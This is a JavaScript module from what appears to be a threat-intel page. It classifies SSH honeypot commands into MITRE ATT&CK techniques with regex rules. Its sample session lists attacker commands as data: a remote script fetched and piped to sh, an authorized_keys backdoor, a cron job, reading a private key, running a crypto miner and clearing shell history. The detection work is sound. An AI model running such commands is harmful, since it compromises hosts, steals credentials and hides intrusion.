// SPDX-FileCopyrightText: Copyright the personal-site contributors
// SPDX-License-Identifier: MIT

// Sessão SSH → ATT&CK (página do projeto Threat Intel) — lógica pura.
// Uma versão simplificada da regra do sensor: cada técnica sai de um padrão
// de comando claro; sem padrão claro, nenhuma técnica (nunca um palpite).
// IDs e nomes do MITRE ATT&CK Enterprise.

export const TACTICS = [
  { id: 'TA0002', name: 'Execution' },
  { id: 'TA0003', name: 'Persistence' },
  { id: 'TA0005', name: 'Defense Evasion' },
  { id: 'TA0006', name: 'Credential Access' },
  { id: 'TA0007', name: 'Discovery' },
  { id: 'TA0011', name: 'Command and Control' },
  { id: 'TA0040', name: 'Impact' },
];

const RULES = [
  { id: 'T1082', name: 'System Information Discovery', tactic: 'TA0007', re: /\buname\s+-\w*a|\/proc\/cpuinfo\b|\blscpu\b|\bnproc\b/ },
  { id: 'T1105', name: 'Ingress Tool Transfer', tactic: 'TA0011', re: /\b(?:wget|curl|tftp)\b[^|;]*\b(?:https?|ftp|tftp):\/\// },
  { id: 'T1059.004', name: 'Unix Shell', tactic: 'TA0002', re: /\|\s*(?:ba|da|z)?sh\b(?!\S)|\b(?:ba)?sh\s+-c\b/ },
  { id: 'T1222.002', name: 'Linux and Mac File and Directory Permissions Modification', tactic: 'TA0005', re: /\bchmod\s+(?:[ugoa]*\+[rwx]+|[0-7]{3,4})\s/ },
  { id: 'T1098.004', name: 'SSH Authorized Keys', tactic: 'TA0003', re: /authorized_keys2?\b/ },
  { id: 'T1053.003', name: 'Cron', tactic: 'TA0003', re: /\bcrontab\b|\/etc\/cron/ },
  { id: 'T1552.004', name: 'Private Keys', tactic: 'TA0006', re: /\.ssh\/id_(?:rsa|dsa|ecdsa|ed25519)\b(?!\.pub)/ },
  { id: 'T1496', name: 'Resource Hijacking', tactic: 'TA0040', re: /\b(?:xmrig|minerd|cpuminer)\b|stratum\+tcp:\/\// },
  { id: 'T1070.003', name: 'Clear Command History', tactic: 'TA0005', re: /\bhistory\s+-c\b|\.bash_history\b|\bunset\s+HISTFILE\b/ },
];

/**
 * As técnicas que um comando mostra, pela ordem das regras, sem repetidos.
 * @param {string} command
 * @returns {{ id: string, name: string, tactic: string }[]}
 */
export function techniquesFor(command) {
  const cmd = String(command ?? '');
  return RULES.filter((r) => r.re.test(cmd)).map(({ id, name, tactic }) => ({ id, name, tactic }));
}

/**
 * A sessão de exemplo: comandos típicos do que um honeypot SSH apanha, com
 * endereços de documentação (RFC 5737, 203.0.113.0/24) e uma chave fictícia.
 */
export const SESSION = [
  'uname -a',
  'cat /proc/cpuinfo | grep name | wc -l',
  'cd /tmp; ls -la',
  'wget http://203.0.113.7/x.sh',
  'chmod +x x.sh',
  'curl -s http://203.0.113.7/k | sh',
  'echo "ssh-rsa AAAAB3Nza…demo" >> ~/.ssh/authorized_keys',
  '(crontab -l; echo "*/5 * * * * /tmp/x.sh") | crontab -',
  'cat ~/.ssh/id_rsa',
  './xmrig -o stratum+tcp://203.0.113.9:3333 -B',
  'history -c',
];

/** Contagem por tática (para a mini-matriz), pela ordem de TACTICS. */
export function tacticTally(commands) {
  const seen = new Map(TACTICS.map((t) => [t.id, new Set()]));
  for (const c of commands) for (const t of techniquesFor(c)) seen.get(t.tactic)?.add(t.id);
  return TACTICS.map((t) => ({ ...t, techniques: [...seen.get(t.id)] }));
}
